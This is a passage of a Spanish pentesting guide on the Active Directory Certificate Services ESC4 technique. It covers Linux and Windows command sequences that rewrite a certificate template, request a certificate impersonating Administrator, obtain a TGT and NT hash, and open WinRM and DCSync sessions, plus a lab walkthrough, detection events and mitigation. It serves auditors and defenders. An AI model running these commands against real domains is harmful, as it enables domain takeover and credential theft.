La cuenta que recibe el permiso puede ser distinta de la que escribe, y eso resulta útil cuando una cuenta controla la plantilla y es otra la que va a pedir el certificado.

Los cambios de atributos se pueden hacer también con `modifyCertTemplate`, que tiene dos ventajas para este trabajo: `-add` añade un indicador o un EKU sin tocar los que ya había, y antes de escribir muestra el valor anterior, que es el que después hará falta para restaurar con `-value`.

```bash
python3 modifyCertTemplate.py -template [PLANTILLA] -add enrollee_supplies_subject -property msPKI-Certificate-Name-Flag -dc-ip [IP_DC] [DOMINIO]/[USUARIO]:[PASSWORD]
python3 modifyCertTemplate.py -template [PLANTILLA] -add "client authentication" -property pKIExtendedKeyUsage -dc-ip [IP_DC] [DOMINIO]/[USUARIO]:[PASSWORD]
python3 modifyCertTemplate.py -template [PLANTILLA] -property msPKI-Certificate-Name-Flag -value [VALOR_ORIGINAL] -dc-ip [IP_DC] [DOMINIO]/[USUARIO]:[PASSWORD]
```

### Permisos sobre el propietario y la DACL

Cuando lo que tenemos es `Write Owner` o `Write Dacl` sin escritura sobre los atributos, antes de lo anterior hay que recorrer el camino de la tabla del Background, que acaba siempre en concedernos el control total. Con `Write Owner` empezamos por hacernos propietarios de la plantilla, sabiendo que **ese cambio no lo vamos a poder deshacer**: Active Directory solo deja que una cuenta sin privilegios [se ponga a sí misma como propietaria](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/e42f988c-72a0-4f8d-a705-7235eac175d9), de modo que devolver la propiedad a quien la tenía queda en manos de un administrador (o de la cuenta de administrador que vamos a suplantar, si el alcance de la auditoría admite usarla para eso). Hay que anotar el propietario original para comunicarlo, y reservar este camino para cuando sea el único que tenemos (con `Write Dacl` disponible, el propietario se deja como está).

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set owner '[DN_PLANTILLA]' [USUARIO]
```

Como propietarios, o con `Write Dacl` desde el principio, el `add genericAll` del apartado anterior nos da el control total, y con él ya se puede modificar la plantilla por cualquiera de los dos caminos.

### Solicitud del certificado

Con la plantilla en las condiciones de ESC1, el certificado se pide con `certipy-ad req`, indicando la CA en `-ca`, la plantilla en `-template` y el servidor de la CA en `-target`, más las dos opciones que hacen el trabajo: **`-upn`**, con el nombre de la cuenta que queremos suplantar, y **`-sid`**, con su SID.

```bash
certipy-ad req -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -target [FQDN_CA] -ca [NOMBRE_CA] -template [PLANTILLA] -upn [CUENTA_OBJETIVO]@[DOMINIO] -sid [SID_OBJETIVO]
```

Con un ticket de Kerberos, `-k` sustituye a `-u` y `-p`, y `-target-ip` fija la dirección de la CA cuando su nombre resuelve a una dirección a la que no llegamos.

```bash
KRB5CCNAME=[USUARIO].ccache certipy-ad req -k -target [FQDN_CA] -target-ip [IP_CA] -dc-host [FQDN_DC] -dc-ip [IP_DC] -ca [NOMBRE_CA] -template [PLANTILLA] -upn [CUENTA_OBJETIVO]@[DOMINIO] -sid [SID_OBJETIVO]
```

El SID hace falta por la actualización [KB5014754](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16) de mayo de 2022, desde la que los certificados de las plantillas que construyen el titular a partir del directorio llevan la extensión `1.3.6.1.4.1.311.25.2` con el SID de la cuenta. El controlador de dominio rechaza la autenticación cuando ese SID es distinto del de la cuenta que se autentica, y también cuando el certificado carece de él y de cualquier otra correspondencia fuerte con la cuenta (un comportamiento que desde febrero de 2025 se aplica por defecto). En una plantilla en la que el titular lo pone el solicitante, ese dato también tiene que ponerlo él, y Certipy incluye en la solicitud el SID indicado en `-sid`, tanto en esa extensión como en una URL del nombre alternativo. El SID de la cuenta objetivo es el del dominio seguido de su RID (`500` para el administrador integrado), y se consulta con `bloodyAD`.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get object [CUENTA_OBJETIVO] --attr objectSid
```

Cuando el objetivo es una cuenta de equipo (la de un controlador de dominio, por ejemplo), `-dns [FQDN_EQUIPO]` ocupa el lugar de `-upn`. Si todo encaja, la CA emite el certificado en el momento y Certipy lo guarda con su clave privada en `[CUENTA_OBJETIVO].pfx`, después de mostrar dos líneas que confirman que la CA ha aceptado la identidad indicada (`Got certificate with UPN` y `Certificate object SID is`). Conviene anotar también el `Request ID` de esa salida, que es el dato con el que al terminar se pide la revocación del certificado.

Si la CA rechaza la solicitud justo después de la modificación, lo primero es esperar unos minutos y repetirla, porque la CA puede tardar en recoger el cambio de la plantilla. Las otras causas habituales son las de cualquier solicitud con Certipy: una dirección de la CA inalcanzable (que se arregla con `-target-ip`) y un tamaño de clave inferior al que fija la plantilla en `Minimum RSA Key Length` (que se indica con `-key-size`).

### Obtención del TGT

Con el certificado, `certipy-ad auth` se autentica ante el KDC mediante PKINIT.

```bash
certipy-ad auth -pfx [CUENTA_OBJETIVO].pfx -dc-ip [IP_DC]
```

Certipy muestra las identidades que contiene el certificado (el UPN y el SID, este último por sus dos vías), obtiene **el TGT de la cuenta suplantada** y lo guarda en `[CUENTA_OBJETIVO].ccache`. Recupera además el hash NT de esa cuenta, que aquí sí tiene valor, porque es una credencial de la víctima que sigue sirviendo mientras no cambie su contraseña (allí donde NTLM esté permitido). A partir de este punto trabajamos con el ticket, que se carga en `KRB5CCNAME` para que cada herramienta lo use con su opción de Kerberos, por ejemplo para abrir una sesión de WinRM o para replicar las credenciales del dominio cuando la cuenta suplantada puede hacerlo.

```bash
export KRB5CCNAME=[CUENTA_OBJETIVO].ccache
evil-winrm -i [FQDN_SERVIDOR] -r [REALM] -K [CUENTA_OBJETIVO].ccache
impacket-secretsdump -just-dc-user '[CUENTA]' '[DOMINIO]/[CUENTA_OBJETIVO]@[FQDN_DC]' -dc-ip [IP_DC] -target-ip [IP_DC] -k -no-pass
```

### Restauración de la plantilla

El certificado ya está emitido y no depende de cómo quede la plantilla, así que en cuanto lo tenemos podemos devolverla a su estado. Si la modificamos con Certipy, `-write-configuration` aplica el fichero JSON que guardó antes de escribir, y `-no-save` evita que haga una copia nueva de la configuración modificada.

```bash
certipy-ad template -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -template [PLANTILLA] -write-configuration [PLANTILLA].json -no-save
```

Si la modificamos a mano, deshacemos cada cambio en orden inverso: los atributos vuelven a los valores que anotamos al principio y el control total se retira con `remove genericAll`. El propietario, si llegamos a cambiarlo, es lo único que queda fuera de nuestro alcance, y hay que comunicarlo para que lo restaure un administrador.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' msPKI-Certificate-Name-Flag -v [VALOR_ORIGINAL]
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] remove genericAll '[DN_PLANTILLA]' [USUARIO]
```

Un `certipy-ad find` como el de la valoración confirma que la plantilla ha quedado igual que al principio.

## Explotación desde Windows

En un equipo Windows con una sesión del dominio el recorrido es el mismo, con **Certify** para modificar la plantilla y pedir el certificado y **Rubeus** para iniciar sesión con él.

### Modificación de la plantilla

Certify 2 tiene un subcomando para esto, `manage-template`, que recibe la plantilla en `--template` y una opción por cada cosa que se puede cambiar. Con control total, las condiciones se cubren con estas órdenes (la inscripción se concede al SID que indiquemos). Con escritura de atributos sirven todas menos `--enroll`, que modifica la DACL.

```powershell
Certify.exe manage-template --template [PLANTILLA] --supply-subject
Certify.exe manage-template --template [PLANTILLA] --enroll [SID_USUARIO]
Certify.exe manage-template --template [PLANTILLA] --manager-approval
Certify.exe manage-template --template [PLANTILLA] --authorized-signatures 0
Certify.exe manage-template --template [PLANTILLA] --client-auth
```

Las opciones funcionan como interruptores (activan lo que está desactivado y desactivan lo que está activado, y en el caso de los permisos conceden o revocan), así que solo hay que lanzar las que correspondan a condiciones pendientes, y conviene repetir el `enum-templates` antes y después para comprobar en qué estado ha quedado cada una. Con la propiedad del objeto o con `Write Dacl`, el paso previo es concedernos la escritura de atributos con `--write-property`, y con `Write Owner`, hacernos antes propietarios con `--owner` (con la misma limitación que desde Linux, porque el propietario original solo lo puede restaurar un administrador).

```powershell
Certify.exe manage-template --template [PLANTILLA] --owner [SID_USUARIO]
Certify.exe manage-template --template [PLANTILLA] --write-property [SID_USUARIO]
```

Otra opción es StandIn, que selecciona la plantilla con `--filter` (el nombre tiene que ser exacto) y separa cada cambio en `--add` y `--remove`, lo que hace más fácil deshacerlo después.

```powershell
StandIn.exe --adcs --filter [PLANTILLA] --ess --add
StandIn.exe --adcs --filter [PLANTILLA] --pend --remove
StandIn.exe --adcs --filter [PLANTILLA] --clientauth --add
StandIn.exe --adcs --filter [PLANTILLA] --ntaccount "[DOMINIO]\[USUARIO]" --enroll --add
```

Y sin ninguna de las dos, los mismos cambios se hacen con PowerView, donde `Set-DomainObject` escribe los atributos (`-XOR` invierte un indicador y `-Set` fija un valor) y `Add-DomainObjectAcl` añade la entrada de inscripción con el GUID del derecho `Enroll`.

```powershell
Set-DomainObject -SearchBase "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]" -Identity [PLANTILLA] -XOR @{'mspki-certificate-name-flag'=1} -Verbose
Set-DomainObject -SearchBase "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]" -Identity [PLANTILLA] -XOR @{'mspki-enrollment-flag'=2} -Verbose
Set-DomainObject -SearchBase "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]" -Identity [PLANTILLA] -Set @{'mspki-ra-signature'=0} -Verbose
Add-DomainObjectAcl -TargetIdentity [PLANTILLA] -PrincipalIdentity [USUARIO] -RightsGUID "0e10c968-78fb-11d2-90d4-00c04f79dc55" -TargetSearchBase "LDAP://CN=Configuration,[DN_BOSQUE]" -Verbose
```

### Solicitud del certificado

`Certify.exe request` pide el certificado con la cuenta que ejecuta el comando, y recibe en `--ca` el servidor y el nombre de la CA (separados por una barra invertida), en `--template` la plantilla, en `--upn` la cuenta que queremos suplantar y en `--sid` su SID.

```powershell
Certify.exe request --ca [FQDN_CA]\[NOMBRE_CA] --template [PLANTILLA] --upn [CUENTA_OBJETIVO] --sid [SID_OBJETIVO]
```

El certificado emitido aparece por pantalla como un PFX codificado en base64, que es el formato que espera Rubeus.

### Obtención del TGT

`Rubeus.exe asktgt` se autentica por PKINIT con ese certificado, que recibe en `/certificate`, y con `/ptt` carga en la sesión actual el ticket de la cuenta suplantada.

```powershell
Rubeus.exe asktgt /user:[CUENTA_OBJETIVO] /certificate:[PFX] /ptt
```

Con el ticket cargado, el acceso se comprueba contra un equipo remoto (el token de la sesión local no cambia por cargar un ticket), y después se restaura la plantilla repitiendo las órdenes de `manage-template` que hayamos lanzado (al ser interruptores, deshacen cada cambio) y devolviendo `--authorized-signatures` a su número original. Las dos excepciones son esa opción y `--owner`, que fijan un valor en lugar de alternarlo.

## Duración y alcance del acceso

Lo que obtenemos con ESC4 es **una credencial de otra cuenta**, y por eso el acceso es el de esa cuenta completa, con sus grupos, sus privilegios y sus permisos sobre cualquier recurso. El TGT dura lo que marque la política de Kerberos del dominio (10 horas con la [configuración por defecto](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/maximum-lifetime-for-user-ticket)), pero se puede volver a pedir mientras el certificado sea válido, y esa validez es la que tenía la plantilla en `Validity Period` en el momento de la emisión (un año si la sobrescribimos con Certipy, lo que tuviera configurado si la modificamos a mano).

El certificado funciona aquí como una clave pública añadida al `authorized_keys` de un servidor SSH, que sigue abriendo la puerta aunque el usuario cambie su contraseña y que solo deja de servir cuando alguien la borra del fichero. Con el certificado ocurre lo mismo: **ni un cambio de contraseña de la víctima ni la restauración de la plantilla lo invalidan**, y solo deja de servir cuando caduca o cuando la CA lo revoca. Para quien audita, eso significa que restaurar la plantilla deja abierto el acceso que ya se ha obtenido, así que el certificado hay que custodiarlo como la credencial que es y pedir su revocación al terminar. Para quien defiende, encontrar una plantilla modificada y arreglarla tampoco basta, porque quedan por localizar y revocar los certificados que se emitieron mientras estuvo así.

## Detección

Desde el lado de la defensa, ESC4 deja rastro en tres momentos: **el cambio en la plantilla**, que queda en el DC en el que se escribe (y más tarde en la CA), **la emisión del certificado**, que queda en la CA, y **la autenticación**, que queda en el DC que entrega el TGT. El primero es el propio de esta técnica, y también el único que permite detectarla antes de que el certificado exista.

| Dónde | Qué registro | Qué dato deja | Qué hace falta para tenerlo |
|---|---|---|---|
| DC | Evento `5136` | Objeto, atributo y valor modificados en la plantilla | Subcategoría `Audit Directory Service Changes` y una entrada de auditoría de escritura en la SACL de la plantilla |
| DC | Evento `4662` | Cuenta que accede a la plantilla y tipo de acceso (escritura de atributos, de la DACL o del propietario) | Subcategoría `Audit Directory Service Access` y la misma entrada en la SACL |
| CA | Eventos `4899` y `4900` | Contenido y permisos de la plantilla antes y después del cambio | Subcategoría `Audit Certification Services`, filtro `Change CA security settings`, indicador `EDITF_AUDITCERTTEMPLATELOAD` y una solicitud posterior al cambio |
| CA | Eventos `4886` y `4887` | Cuenta que solicita el certificado y atributos de la solicitud | Subcategoría `Audit Certification Services` y filtro `Issue and manage certificate requests` |
| CA | Base de datos de certificados emitidos | Copia de cada solicitud y de cada certificado, con la cuenta que lo pidió | La CA la mantiene siempre |
| DC | Evento `4768` | Cuenta autenticada, tipo de preautenticación y emisor, número de serie y huella del certificado | Subcategoría `Audit Kerberos Authentication Service` |

### Cambios en la plantilla

El cambio se escribe por LDAP en un controlador de dominio, y ese DC lo recoge en el evento [`5136`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5136) ("A directory service object was modified"), que indica la cuenta que escribe, el objeto, su clase (`pKICertificateTemplate`), el atributo y el valor. El evento solo se genera si la plantilla tiene una **entrada de auditoría de escritura en su SACL**, algo que hay que configurar expresamente en los objetos del contenedor de plantillas. Con ella, el DC registra también el evento [`4662`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4662) ("An operation was performed on an object"), con la cuenta y el tipo de acceso, que diferencia la escritura de atributos de la modificación de la DACL (`WRITE_DAC`) y del cambio de propietario (`WRITE_OWNER`).

Los atributos que interesan en el `5136` son los de la tabla del Background, y de todos ellos el más significativo es **`msPKI-Certificate-Name-Flag`** cuando pasa a tener activo el bit `0x1`, seguido de `nTSecurityDescriptor`, `msPKI-Enrollment-Flag`, `msPKI-RA-Signature`, `pKIExtendedKeyUsage` y `msPKI-Certificate-Application-Policy`. Una sobrescritura con Certipy deja además una huella reconocible, porque escribe todos esos atributos a la vez y desde la misma cuenta.

La CA deja su propio rastro de los cambios con los eventos `4899` ("A Certificate Services template was updated") y `4900` ("Certificate Services template security was updated"), que guardan el contenido o los permisos anteriores junto con los nuevos. Además de la auditoría habitual de la CA, [necesitan un indicador propio](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/dn786432%28v=ws.11%29), `EDITF_AUDITCERTTEMPLATELOAD`, que se activa con `certutil -setreg policy\EditFlags +EDITF_AUDITCERTTEMPLATELOAD`. Tienen una limitación importante, y es que **la CA los genera al recibir la siguiente solicitud de esa plantilla**, que es el momento en que compara la copia que tiene en memoria con la del directorio, y hasta entonces el cambio pasa inadvertido para ella. Sirven por tanto para reconstruir lo ocurrido y para alertar en el momento del abuso (la solicitud del atacante puede ser la que los dispare), pero quedan en nada si el servidor de la CA se reinicia entre el cambio y la solicitud. Tampoco recogen qué cuenta hizo el cambio (ese dato solo lo dan el `5136` y el `4662`), así que en la práctica el `4899` se correlaciona con el `4887` que llega a continuación, donde sí figura quién pide el certificado. Sobre el contenido del `4899` (y del `4898`, que la CA registra al cargar una plantilla) hay [reglas públicas](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_adcs_certificate_template_configuration_vulnerability.yml) que alertan cuando el contenido nuevo de la plantilla incluye `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, sola o acompañada de un EKU de autenticación.

### Emisión del certificado

El segundo rastro queda en la CA, que registra la solicitud en el evento `4886` y la emisión en el `4887`, los dos con la cuenta que hace la petición (`Requester`) y con sus atributos (`Attributes`). Ninguno de los dos recoge las extensiones del certificado, así que el titular alternativo queda fuera de ellos como norma general, pero Certipy envía además el nombre indicado en `-upn` como atributo de la solicitud. En ese caso `Attributes` contiene `CertificateTemplate:[PLANTILLA]` junto con `SAN:upn=[CUENTA_OBJETIVO]@[DOMINIO]` (seguido, cuando se usa `-sid`, de una URL con el SID), que es el patrón que buscan [las reglas de detección públicas de ESC1](https://research.splunk.com/endpoint/cbe761fc-d945-4c8c-a71d-e26d12255d32/). Compararlo con la cuenta de `Requester` es lo que confirma que el certificado se ha pedido a nombre de otra.

La referencia completa es la **base de datos de la CA**, que guarda cada solicitud tal como llegó. `certutil -view` permite consultarla, y con `-v` y la columna `RawRequest` muestra la solicitud ya interpretada, incluido el nombre alternativo que pidió el solicitante, junto a la cuenta que la envió.

```powershell
certutil -v -view -restrict "Disposition=20,CertificateTemplate=[OID_PLANTILLA]" -out RequesterName,RawRequest
```

Las plantillas de las versiones 2 y posteriores se indican en la restricción por su OID (el de la plantilla, que se consulta con `certutil -template`) y las de la versión 1, por su nombre.

### Autenticación con el certificado

El tercer rastro queda en el DC, que registra cada TGT que emite en el evento [`4768`](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768). Una autenticación con certificado se distingue por el campo `Pre-Authentication Type`, que vale `16` (frente al `2` de una contraseña), y por el bloque `Certificate Information`, con el emisor, el número de serie y la huella del certificado. En ESC4 la cuenta que figura en el evento es la **víctima**, y lo que delata el abuso es el cruce con la CA: el número de serie lleva a un certificado que pidió otra cuenta.

Los intentos fallidos también dejan señal, porque cuando el certificado llega sin el SID de la cuenta, o con el de otra, el KDC rechaza la autenticación y lo anota en el registro `System` del DC con los eventos `39` y `41` del origen `Kdcsvc` (el primero para un certificado sin correspondencia fuerte con la cuenta y el segundo para un SID que no coincide).

### Criterios de alerta

ESC4 tiene una señal que casi no admite usos legítimos, porque **las plantillas de un dominio cambian muy pocas veces** y cuando lo hacen es dentro de una tarea planificada de quien administra la PKI. La primera alerta se define por tanto sobre cualquier `5136` cuyo objeto sea una plantilla, con prioridad máxima cuando el atributo es `msPKI-Certificate-Name-Flag` o `nTSecurityDescriptor` y la cuenta que escribe no pertenece al equipo de la PKI. La segunda, sobre los `4899` y `4900`, que confirman el cambio desde la CA aunque lleguen más tarde. La tercera es la de las solicitudes en las que el nombre pedido es distinto del de la cuenta que lo pide (en `Attributes` del `4887` o en la base de datos), y la cuarta, la de los `4768` con certificado para cuentas privilegiadas que nunca se autentican así.

Para la parte preventiva, Microsoft Defender for Identity incluye dos [evaluaciones de postura](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates) dedicadas a ESC4, una para la DACL de las plantillas y otra para su propietario, que avisan cuando un grupo integrado sin privilegios (como `Authenticated Users` o `Domain Users`) tiene permisos que permiten cambiar la plantilla.

## Mitigación

Como el abuso nace de un permiso de control en manos de quien no debería tenerlo, la medida principal es **revisar el propietario y la DACL de todas las plantillas** y dejar el control solo a `Domain Admins`, `Enterprise Admins` y, si existe, a un grupo dedicado a la PKI. Ese grupo y sus miembros tienen que tratarse con el mismo cuidado que un administrador del dominio, porque quien puede escribir en una plantilla publicada puede obtener un certificado a nombre de cualquiera, y eso incluye a los equipos de soporte o de mantenimiento en los que se delega la gestión de las plantillas.

Las protecciones de la propia plantilla (la aprobación de un responsable, las firmas autorizadas o un permiso de inscripción restringido) no mitigan ESC4, ya que son justo los atributos que el permiso de control deja reescribir. Lo que sí reduce la exposición es retirar de la CA las plantillas que no se utilizan, puesto que una plantilla sin publicar no se puede explotar por esta vía, y activar la auditoría de escritura en el contenedor de plantillas para que cualquier cambio quede registrado. Cuando se detecta una plantilla modificada, además de restaurarla hay que revisar en la base de datos de la CA qué certificados se emitieron mientras estuvo así y revocarlos.

## Caso de uso: identificación y explotación

Este apartado recorre la técnica completa en PingPong, el entorno que utilizo como ejemplo, con los comandos tal como los ejecuté y la captura de cada resultado.

| Dato | Valor en PingPong |
|---|---|
| Dominio | `ping.htb` |
| DC y CA | `dc1.ping.htb`, el mismo servidor para los dos roles (la CA es `ping-DC1-CA`) |
| Cuenta con control sobre la plantilla | `r.martinelli`, del dominio `pong.htb`, con el que `ping.htb` tiene una relación de confianza |
| Cuenta que solicita el certificado | `c.roberts`, de `ping.htb` y sin privilegios |
| Cuenta suplantada | `Administrator`, de `ping.htb` |
| Autenticación | Solo Kerberos, con NTLM deshabilitado |
| Herramientas | Certipy 5.0.4, bloodyAD y evil-winrm-py 1.7.0 |

### Permisos de r.martinelli

Parto de dos tickets de Kerberos guardados en el directorio de trabajo, el de `c.roberts` y el de `r.martinelli`. Los comandos de `r.martinelli` van con `proxychains` porque el KDC de su dominio solo es alcanzable a través de un túnel.

Antes de consultar el directorio de `ping.htb` con esta cuenta solicito el ticket de servicio de `ldap/DC1.ping.htb` con `kvno`, la utilidad de MIT Kerberos que [obtiene el ticket del servicio indicado](https://web.mit.edu/kerberos/krb5-latest/doc/user/user_commands/kvno.html), lo guarda en el ccache y muestra su número de versión de clave. Utiliza la librería Kerberos del sistema, cuyo `krb5.conf` describe los dos realms, y deja el ticket listo para que `bloodyAD` lo reutilice. Después lanzo el `get writable` sobre `ping.htb` con la identidad de `r.martinelli`.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q kvno ldap/DC1.ping.htb@PING.HTB

KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k get writable
```

![kvno obtiene el ticket de ldap/DC1.ping.htb y bloodyAD get writable lista la plantilla SmartcardAuthentication con permisos de escritura, de propietario y de DACL](image-20261129-100850.png)

`kvno` responde con `kvno = 7`, lo que confirma la emisión del ticket. El `get writable` lista, además de las entradas comunes, el objeto de `ForeignSecurityPrincipals` que representa a la propia cuenta, con el SID acabado en `1124`, y la plantilla de certificado `SmartcardAuthentication`. Sobre esta última `r.martinelli` tiene tres permisos, escritura de sus atributos (`permission: WRITE`), cambio de propietario (`OWNER: WRITE`) y modificación de la DACL (`DACL: WRITE`). El supuesto es que le llegan por su pertenencia a `CA Managers`. Son los tres permisos que entrega de una vez la casilla "Write" de la consola de plantillas.

### Configuración de la plantilla

Antes de modificarla consulto su configuración con `certipy-ad find`, sin `-vulnerable`, y recorto la salida con `grep -A 45` a las líneas de esa plantilla. La consulta la hago con el ticket de `c.roberts`, que basta para leer las plantillas.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad find -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.93.192 | grep -A 45 'Template Name.*SmartcardAuthentication'
```

![certipy-ad find: configuración y permisos de la plantilla SmartcardAuthentication](image-20261129-102314.png)

La CA `ping-DC1-CA` publica la plantilla, que está habilitada y admite autenticación de cliente (`Client Authentication: True`) sin aprobación de un responsable ni firmas autorizadas. Con eso cumple dos de las cuatro condiciones de ESC1. Faltan la del titular, porque `Enrollee Supplies Subject` aparece como `False` y los indicadores de `Certificate Name Flag` hacen que la CA lo construya a partir de la cuenta que solicita el certificado, y la de inscripción, limitada a `Domain Admins` y `Enterprise Admins`.

| Condición | Valor en PingPong |
|---|---|
| Plantilla publicada y habilitada | `ping-DC1-CA` y `True` |
| El solicitante indica el titular | `False` |
| EKU válido para autenticarse | `True`, con `Client Authentication` |
| Sin aprobación ni firmas | `False` y `0` |
| Permiso de inscripción | `Domain Admins` y `Enterprise Admins` |

El bloque `Object Control Permissions` de la captura solo nombra a `Administrator` como propietario y a `Domain Admins` y `Enterprise Admins` en el resto de campos, sin rastro de `r.martinelli` ni de ningún grupo suyo, a pesar de lo que acaba de devolver `get writable`. Encaja con la limitación de Certipy 5.0.4 descrita en la identificación (quien tiene la escritura queda fuera de `Enrollment Rights`, así que carece de derechos extendidos sobre la plantilla), y es la razón por la que los permisos conviene consultarlos también con la cuenta que los tiene. El otro detalle que deja la captura es `Validity Period`, que en esta plantilla es de 100 años.

### Titular indicado en la solicitud

La primera condición la resuelvo escribiendo el valor `1` en `msPKI-Certificate-Name-Flag` con `bloodyAD set object`, autenticado como `r.martinelli`. El valor sustituye a los indicadores anteriores y deja activo únicamente `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k set object 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' msPKI-Certificate-Name-Flag -v 1
```

![bloodyAD set object actualiza msPKI-Certificate-Name-Flag en la plantilla](image-20261129-102410.png)

`bloodyAD` confirma la actualización del atributo.

### Permiso de inscripción

Para la segunda concedo control total sobre la plantilla con `add genericAll`, que incluye el derecho de inscripción. El destinatario es `c.roberts`, indicado por su SID, para solicitar el certificado con la cuenta de `ping.htb` que ya utilizaba contra esta CA.

```bash
KRB5CCNAME=r.martinelli.ccache proxychains -q bloodyAD --host DC1.ping.htb -d ping.htb -k add genericAll 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' 'S-1-5-21-750635624-2058721901-1932338391-2617'
```

![bloodyAD add genericAll concede el control total sobre la plantilla al SID de c.roberts](image-20261129-102437.png)

### Solicitud del certificado

Con la plantilla en esas condiciones pido el certificado con `certipy-ad req` y el ticket de `c.roberts`. `-upn` indica el titular que quiero en el certificado, `administrator@ping.htb`, y `-sid`, su SID, el del dominio seguido del RID `500`. Añado `-target-ip` para fijar la dirección de la CA.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad req -k -target dc1.ping.htb -target-ip 10.129.93.192 -dc-host dc1.ping.htb -dc-ip 10.129.93.192 -ca ping-DC1-CA -template SmartcardAuthentication -upn administrator@ping.htb -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
```

![certipy-ad req: la CA emite el certificado con el UPN administrator@ping.htb y se guarda en administrator.pfx](image-20261129-102538.png)

La CA emite el certificado con el UPN `administrator@ping.htb` y el SID de `Administrator`, y `certipy` lo guarda en `administrator.pfx`.

### Autenticación como Administrator

Me autentico con él por PKINIT con `certipy-ad auth`, que solo necesita el fichero y la dirección del DC.

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.93.192
```

![certipy-ad auth: identidades del certificado, TGT guardado en administrator.ccache y hash NT de la cuenta](image-20261129-102615.png)

`certipy` muestra las identidades del certificado, el UPN y el SID por sus dos vías, obtiene el TGT de `administrator@ping.htb` y lo guarda en `administrator.ccache`. Recupera además el hash NT de la cuenta.

### Sesión de WinRM

Con el ticket abro la sesión de WinRM en DC1, esta vez sin `proxychains`, porque el KDC de `PING.HTB` es alcanzable desde mi equipo.

```bash
KRB5CCNAME=administrator.ccache evil-winrm-py -i dc1.ping.htb -k
```

![Sesión de evil-winrm-py en dc1.ping.htb como administrator@PING.HTB y salida de whoami](image-20261129-102643.png)

La sesión se abre como `administrator@PING.HTB` y `whoami` devuelve `ping\administrator`.

### Restauración de la plantilla

Las capturas terminan aquí, con la plantilla todavía modificada, y en una auditoría faltaría devolverla a su estado deshaciendo los dos cambios. El control total de `c.roberts` se retira con `remove genericAll`, y `msPKI-Certificate-Name-Flag` vuelve a su valor original, que se puede reconstruir a partir de los tres indicadores que mostraba `certipy` (`SubjectAltRequireUpn`, `SubjectRequireEmail` y `SubjectRequireDirectoryPath`, es decir, `0x02000000`, `0x20000000` y `0x80000000`). La suma es `0xA2000000`, que como entero de 32 bits con signo (así lo guarda el directorio) es `-1577058304`, y leer el atributo con `get object` antes de escribirlo ahorra el cálculo. El certificado de `Administrator` seguiría siendo válido después de restaurarla, y con la validez de esta plantilla lo sería durante 100 años.

## Laboratorios de práctica

Para practicar la técnica sin montar la configuración a mano, dos proyectos públicos incluyen una plantilla con un permiso de control delegado ya preparada: [GOAD](https://github.com/Orange-Cyberdefense/GOAD), un laboratorio de Active Directory, y el [módulo de ADCS de Ludus](https://github.com/badsectorlabs/ludus_adcs), que la crea al activar su opción de ESC4.

## Fuentes

- [Certified Pre-Owned, de Will Schroeder y Lee Christensen](https://specterops.io/research/certified-pre-owned/)
- [ESC4 en la documentación de Certify](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc4-vulnerable-certificate-template-access-control)
- [Referencia de comandos de Certify](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/1-command-overview)
- [ESC1 en la documentación de Certify](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc1-misconfigured-client-authentication)
- [ESC1 y ESC4 en la wiki de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [Certipy 5.1.0, con el SID opcional en la configuración por defecto de ESC4](https://github.com/ly4k/Certipy/releases/tag/5.1.0)
- [La relación ADCSESC4 en la documentación de BloodHound](https://bloodhound.specterops.io/resources/edges/adcs-esc4)
- [La relación ADCSESC1 en la documentación de BloodHound](https://bloodhound.specterops.io/resources/edges/adcs-esc1)
- [La relación WritePKINameFlag en la documentación de BloodHound](https://bloodhound.specterops.io/resources/edges/write-pki-name-flag)
- [Access controls, en The Hacker Recipes](https://www.thehacker.recipes/ad/movement/adcs/access-controls)
- [Grant rights, en The Hacker Recipes](https://www.thehacker.recipes/ad/movement/dacl/grant-rights)
- [Grant ownership, en The Hacker Recipes](https://www.thehacker.recipes/ad/movement/dacl/grant-ownership)
